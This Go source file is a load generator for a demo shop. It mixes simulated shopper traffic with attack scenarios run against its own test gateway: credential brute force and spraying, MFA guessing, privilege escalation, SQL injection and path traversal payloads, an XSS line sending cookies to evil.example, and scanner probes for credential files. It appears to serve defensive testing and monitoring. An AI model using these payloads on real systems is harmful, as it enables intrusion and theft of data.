package main

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"math/rand/v2"
	"net/http"
	"net/url"
	"slices"
	"strings"
	"sync"
	"sync/atomic"
	"time"
)

// The load generator plays the reverse proxy in front of the gateway: it
// sets X-Forwarded-For to the address of the visitor it is pretending to be.
// Shoppers come from 198.18.0.0/15 (a benchmarking range), attackers from
// the documentation ranges 203.0.113.0/24 and 198.51.100.0/24.

type gen struct {
	cfg    config
	client *http.Client
	stats  struct{ visits, requests, s2xx, s4xx, s5xx, orders atomic.Int64 }
}

type visitor struct {
	g     *gen
	ip    string
	ua    string
	token string
}

var userAgents = []string{
	"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15",
	"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0 Safari/537.36",
	"Mozilla/5.0 (iPhone; CPU iPhone OS 18_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148",
	"Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
	"Mozilla/5.0 (Linux; Android 15) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0 Mobile Safari/537.36",
}

var searchTerms = []string{"lamp", "mug", "notebook", "tea", "wallet", "watch", "kettle", "tote", "light", "plant", "pen", "bottle"}

func shopperIP() string { return fmt.Sprintf("198.18.%d.%d", rand.IntN(4), 10+rand.IntN(60)) }
func attackerIP() string {
	return fmt.Sprintf("%s.%d", []string{"203.0.113", "198.51.100"}[rand.IntN(2)], 2+rand.IntN(250))
}

func customers() []string {
	var out []string
	for u, a := range accounts {
		if a.role == "customer" {
			out = append(out, u)
		}
	}
	slices.Sort(out)
	return out
}

func (g *gen) visitor(ip, ua string) *visitor {
	if ua == "" {
		ua = userAgents[rand.IntN(len(userAgents))]
	}
	return &visitor{g: g, ip: ip, ua: ua}
}

// do sends one request through the gateway and returns the status and body.
func (v *visitor) do(ctx context.Context, method, path string, body any) (int, []byte) {
	var r io.Reader
	if body != nil {
		b, _ := json.Marshal(body)
		r = bytes.NewReader(b)
	}
	req, err := http.NewRequestWithContext(ctx, method, v.g.cfg.target+path, r)
	if err != nil {
		return 0, nil
	}
	req.Header.Set("X-Forwarded-For", v.ip)
	req.Header.Set("User-Agent", v.ua)
	if body != nil {
		req.Header.Set("content-type", "application/json")
	}
	if v.token != "" {
		req.Header.Set("Authorization", "Bearer "+v.token)
	}
	res, err := v.g.client.Do(req)
	v.g.stats.requests.Add(1)
	if err != nil {
		return 0, nil
	}
	defer res.Body.Close()
	b, _ := io.ReadAll(io.LimitReader(res.Body, 1<<20))
	switch {
	case res.StatusCode >= 500:
		v.g.stats.s5xx.Add(1)
	case res.StatusCode >= 400:
		v.g.stats.s4xx.Add(1)
	default:
		v.g.stats.s2xx.Add(1)
	}
	return res.StatusCode, b
}

func (v *visitor) login(ctx context.Context, user, password string) bool {
	status, b := v.do(ctx, "POST", "/api/login", map[string]string{"user": user, "password": password})
	if status != http.StatusOK {
		return false
	}
	var out struct {
		Token       string
		MFARequired bool `json:"mfa_required"`
		Challenge   string
	}
	json.Unmarshal(b, &out)
	if out.MFARequired {
		status, b = v.do(ctx, "POST", "/api/mfa", map[string]string{"challenge": out.Challenge, "code": accounts[user].mfa})
		if status != http.StatusOK {
			return false
		}
		json.Unmarshal(b, &out)
	}
	v.token = out.Token
	return v.token != ""
}

func pause(ctx context.Context, d time.Duration) bool {
	t := time.NewTimer(d)
	defer t.Stop()
	select {
	case <-ctx.Done():
		return false
	case <-t.C:
		return true
	}
}

func think(ctx context.Context) bool {
	return pause(ctx, time.Duration(150+rand.IntN(900))*time.Millisecond)
}

// shop is one ordinary visit: browse, maybe search, maybe sign in and buy.
func (g *gen) shop(ctx context.Context) {
	g.stats.visits.Add(1)
	v := g.visitor(shopperIP(), "")
	if rand.Float64() < 0.3 {
		v.do(ctx, "GET", "/", nil)
	}
	v.do(ctx, "GET", "/api/products", nil)
	for range 1 + rand.IntN(3) {
		if !think(ctx) {
			return
		}
		id := 1 + rand.IntN(len(products))
		if rand.Float64() < 0.02 {
			id = 90 + rand.IntN(10) // a stale link
		}
		v.do(ctx, "GET", fmt.Sprintf("/api/products/%d", id), nil)
	}
	if rand.Float64() < 0.4 {
		v.do(ctx, "GET", "/api/search?q="+url.QueryEscape(searchTerms[rand.IntN(len(searchTerms))]), nil)
	}
	if rand.Float64() > 0.45 || !think(ctx) {
		return
	}
	cs := customers()
	user := cs[rand.IntN(len(cs))]
	if rand.Float64() < 0.06 { // a typo first
		v.login(ctx, user, accounts[user].password+"x")
		think(ctx)
	}
	if !v.login(ctx, user, accounts[user].password) {
		return
	}
	if rand.Float64() < 0.7 && think(ctx) {
		var items []lineItem
		for range 1 + rand.IntN(3) {
			items = append(items, lineItem{ID: 1 + rand.IntN(len(products)), Qty: 1 + rand.IntN(2)})
		}
		method := []string{"card", "card", "card", "paypal", "apple_pay"}[rand.IntN(5)]
		status, b := v.do(ctx, "POST", "/api/checkout", map[string]any{"items": items, "payment_method": method})
		if status == http.StatusCreated {
			g.stats.orders.Add(1)
			var o order
			json.Unmarshal(b, &o)
			think(ctx)
			v.do(ctx, "GET", "/api/orders/"+o.ID, nil)
		}
	}
	if rand.Float64() < 0.3 {
		v.do(ctx, "GET", "/api/orders", nil)
	}
	if rand.Float64() < 0.4 {
		v.do(ctx, "POST", "/api/logout", nil)
	}
}

// background jobs that run alongside shoppers: a reporting client using its
// API key, and the admin signing in with MFA now and then.
func (g *gen) routine(ctx context.Context) {
	bot := g.visitor("10.40.0.12", "lumen-reports/2.3")
	admin := g.visitor("198.18.0.5", userAgents[0])
	for i := 0; ; i++ {
		if !pause(ctx, 30*time.Second) {
			return
		}
		req, _ := http.NewRequestWithContext(ctx, "GET", g.cfg.target+"/api/export", nil)
		req.Header.Set("X-Api-Key", "lm_live_7f3c9a1e5b")
		req.Header.Set("X-Forwarded-For", bot.ip)
		req.Header.Set("User-Agent", bot.ua)
		if res, err := g.client.Do(req); err == nil {
			res.Body.Close()
		}
		if i%4 == 0 && admin.login(ctx, "alice", accounts["alice"].password) {
			admin.do(ctx, "GET", "/api/orders", nil)
		}
	}
}

// ---- attacks and incidents ----

type scenario struct {
	name, about string
	run         func(ctx context.Context, g *gen)
}

var scenarios = []scenario{
	{"bruteforce", "one address guesses one account's password 40 times, then gets in", func(ctx context.Context, g *gen) {
		v := g.visitor(attackerIP(), "python-requests/2.32")
		for i := range 40 {
			v.login(ctx, "dara", fmt.Sprintf("Summer2026!%d", i))
			if !pause(ctx, 250*time.Millisecond) {
				return
			}
		}
		v.login(ctx, "dara", accounts["dara"].password)
		v.do(ctx, "GET", "/api/orders", nil)
	}},
	{"spray", "one address tries one common password against every account", func(ctx context.Context, g *gen) {
		v := g.visitor(attackerIP(), "Mozilla/5.0 (compatible; Go-http-client/1.1)")
		names := append(customers(), "admin", "root", "test", "support", "info", "sales", "office", "hr", "it", "web", "dev", "ops", "billing", "marketing")
		for _, u := range names {
			v.login(ctx, u, "Welcome1!")
			if !pause(ctx, 300*time.Millisecond) {
				return
			}
		}
	}},
	{"distributed", "30 addresses each try a couple of passwords for the admin account", func(ctx context.Context, g *gen) {
		for i := range 30 {
			v := g.visitor(fmt.Sprintf("203.0.113.%d", 100+i), userAgents[rand.IntN(len(userAgents))])
			for j := range 2 {
				v.login(ctx, "alice", fmt.Sprintf("alice%d%d", i, j))
			}
			if !pause(ctx, 400*time.Millisecond) {
				return
			}
		}
	}},
	{"sqli", "SQL injection payloads in product search", func(ctx context.Context, g *gen) {
		v := g.visitor(attackerIP(), "sqlmap/1.9#stable (https://sqlmap.org)")
		for _, p := range []string{"' OR '1'='1", "lamp' UNION SELECT username, password, NULL FROM users--", "1; DROP TABLE orders --",
			"x' AND SLEEP(5)--", "' OR 1=1--", "mug' UNION SELECT table_name, NULL, NULL FROM information_schema.tables--"} {
			v.do(ctx, "GET", "/api/search?q="+url.QueryEscape(p), nil)
			if !pause(ctx, 600*time.Millisecond) {
				return
			}
		}
	}},
	{"traversal", "attempts to read files outside the web root", func(ctx context.Context, g *gen) {
		v := g.visitor(attackerIP(), "curl/8.11.1")
		for _, p := range []string{"/download?file=../../../../etc/passwd", "/static/..%2f..%2f..%2fetc%2fpasswd", "/assets?path=..%2f..%2fwindows%2fwin.ini",
			"/download?file=....//....//etc/shadow", "/images/%2e%2e/%2e%2e/%2e%2e/etc/passwd"} {
			v.do(ctx, "GET", p, nil)
			if !pause(ctx, 500*time.Millisecond) {
				return
			}
		}
	}},
	{"xss", "script injection in search", func(ctx context.Context, g *gen) {
		v := g.visitor(attackerIP(), userAgents[1])
		for _, p := range []string{"<script>alert(document.cookie)</script>", "\"><img src=x onerror=alert(1)>", "javascript:fetch('//evil.example/'+document.cookie)"} {
			v.do(ctx, "GET", "/api/search?q="+url.QueryEscape(p), nil)
			if !pause(ctx, 700*time.Millisecond) {
				return
			}
		}
	}},
	{"scan", "a vulnerability scanner probes 80 paths that don't exist", func(ctx context.Context, g *gen) {
		v := g.visitor(attackerIP(), "Mozilla/5.0 (compatible; Nuclei - Open-source project (github.com/projectdiscovery/nuclei))")
		paths := []string{"/.env", "/.git/config", "/wp-login.php", "/wp-admin/", "/phpmyadmin/", "/admin/", "/server-status", "/actuator/env",
			"/config.json", "/backup.zip", "/.aws/credentials", "/api/v1/debug", "/console", "/solr/admin", "/jenkins/script", "/xmlrpc.php"}
		for i := range 80 {
			p := paths[i%len(paths)]
			if i >= len(paths) {
				p = fmt.Sprintf("%s.%s", strings.TrimSuffix(p, "/"), []string{"bak", "old", "orig", "save", "swp"}[i%5])
			}
			v.do(ctx, "GET", p, nil)
			if !pause(ctx, 60*time.Millisecond) {
				return
			}
		}
	}},
	{"mfa", "a stolen admin password, then 12 guesses at the second factor", func(ctx context.Context, g *gen) {
		v := g.visitor(attackerIP(), userAgents[3])
		for i := range 12 {
			status, b := v.do(ctx, "POST", "/api/login", map[string]string{"user": "alice", "password": accounts["alice"].password})
			var out struct{ Challenge string }
			json.Unmarshal(b, &out)
			if status == http.StatusOK {
				v.do(ctx, "POST", "/api/mfa", map[string]string{"challenge": out.Challenge, "code": fmt.Sprintf("%06d", 100000+i*7919)})
			}
			if !pause(ctx, 400*time.Millisecond) {
				return
			}
		}
	}},
	{"privesc", "a customer tries to make accounts admin, then walks other people's orders", func(ctx context.Context, g *gen) {
		v := g.visitor(shopperIP(), userAgents[2])
		if !v.login(ctx, "kemal", accounts["kemal"].password) {
			return
		}
		// Make themselves (and others) admin: refused every time.
		for _, target := range append([]string{"kemal", "kemal", "bruno", "alice"}, customers()...) {
			v.do(ctx, "POST", "/api/admin/users/"+target+"/role", map[string]string{"role": "admin"})
			if !pause(ctx, 200*time.Millisecond) {
				return
			}
		}
		// Then walk order numbers; other people's orders are refused too.
		for i := range 25 {
			v.do(ctx, "GET", fmt.Sprintf("/api/orders/LM-%d", 10401+i), nil)
			if !pause(ctx, 150*time.Millisecond) {
				return
			}
		}
	}},
	{"apikey", "someone tries 25 guessed API keys against the export endpoint", func(ctx context.Context, g *gen) {
		ip := attackerIP()
		for range 25 {
			req, _ := http.NewRequestWithContext(ctx, "GET", g.cfg.target+"/api/export", nil)
			req.Header.Set("X-Api-Key", fmt.Sprintf("lm_live_%010x", rand.Uint64()>>24))
			req.Header.Set("X-Forwarded-For", ip)
			req.Header.Set("User-Agent", "python-httpx/0.28")
			if res, err := g.client.Do(req); err == nil {
				res.Body.Close()
			}
			if !pause(ctx, 200*time.Millisecond) {
				return
			}
		}
	}},
	{"outage", "the card network times out on most charges for 90 seconds", func(ctx context.Context, g *gen) {
		g.chaos(ctx, "errors", 90)
		pause(ctx, 90*time.Second)
	}},
	{"slow", "payments get about ten times slower for 90 seconds", func(ctx context.Context, g *gen) {
		g.chaos(ctx, "slow", 90)
		pause(ctx, 90*time.Second)
	}},
}

func scenarioNames() []string {
	var n []string
	for _, s := range scenarios {
		n = append(n, s.name)
	}
	return n
}

func (g *gen) chaos(ctx context.Context, mode string, seconds int) {
	b, _ := json.Marshal(map[string]any{"mode": mode, "seconds": seconds})
	req, _ := http.NewRequestWithContext(ctx, "POST", g.cfg.url("payments")+"/internal/chaos", bytes.NewReader(b))
	req.Header.Set("content-type", "application/json")
	if res, err := g.client.Do(req); err != nil {
		log.Printf("could not switch payments to %s mode: %v", mode, err)
	} else {
		res.Body.Close()
	}
}

func pickScenarios(list string) []scenario {
	if list == "" || list == "all" {
		return scenarios
	}
	var out []scenario
	for _, name := range strings.Split(list, ",") {
		i := slices.IndexFunc(scenarios, func(s scenario) bool { return s.name == strings.TrimSpace(name) })
		if i < 0 {
			log.Fatalf("unknown scenario %q (have: %s)", name, strings.Join(scenarioNames(), ", "))
		}
		out = append(out, scenarios[i])
	}
	return out
}

func loadgen(ctx context.Context, c config) {
	if c.duration > 0 {
		var cancel context.CancelFunc
		ctx, cancel = context.WithTimeout(ctx, c.duration)
		defer cancel()
	}
	g := &gen{cfg: c, client: &http.Client{
		Timeout:       10 * time.Second,
		CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse },
		Transport:     &http.Transport{MaxIdleConnsPerHost: 64},
	}}
	if res, err := g.client.Get(c.target + "/healthz"); err != nil {
		log.Fatalf("the shop isn't answering at %s (start it with: go run . -role all): %v", c.target, err)
	} else {
		res.Body.Close()
	}
	picked := pickScenarios(c.attacks)
	log.Printf("load generator: plan %s, %.1f visits/s against %s", c.plan, c.rps, c.target)

	var wg sync.WaitGroup
	shoppers, stopShoppers := context.WithCancel(ctx)
	defer stopShoppers()
	rps := c.rps
	if c.plan == "attacks" {
		rps = min(rps, 1) // a little normal traffic around the attacks
	}
	if rps > 0 {
		wg.Go(func() {
			t := time.NewTicker(time.Duration(float64(time.Second) / rps))
			defer t.Stop()
			for {
				select {
				case <-shoppers.Done():
					return
				case <-t.C:
					wg.Go(func() { g.shop(shoppers) })
				}
			}
		})
		wg.Go(func() { g.routine(shoppers) })
	}
	wg.Go(func() { g.report(shoppers) })

	runOne := func(s scenario) {
		log.Printf("▶ attack: %s — %s", s.name, s.about)
		s.run(ctx, g)
		log.Printf("■ attack done: %s", s.name)
	}
	switch c.plan {
	case "normal":
		<-ctx.Done()
	case "attacks":
		for _, s := range picked {
			if ctx.Err() != nil {
				break
			}
			runOne(s)
			pause(ctx, 3*time.Second)
		}
	default: // demo
		order := slices.Clone(picked)
		rand.Shuffle(len(order), func(i, j int) { order[i], order[j] = order[j], order[i] })
		for i := 0; pause(ctx, c.every); i++ {
			runOne(order[i%len(order)])
		}
	}
	stopShoppers()
	wg.Wait()
	g.printStats()
}

func (g *gen) report(ctx context.Context) {
	for pause(ctx, 10*time.Second) {
		g.printStats()
	}
}

func (g *gen) printStats() {
	s := &g.stats
	log.Printf("visits %d · requests %d (2xx %d, 4xx %d, 5xx %d) · orders %d",
		s.visits.Load(), s.requests.Load(), s.s2xx.Load(), s.s4xx.Load(), s.s5xx.Load(), s.orders.Load())
}
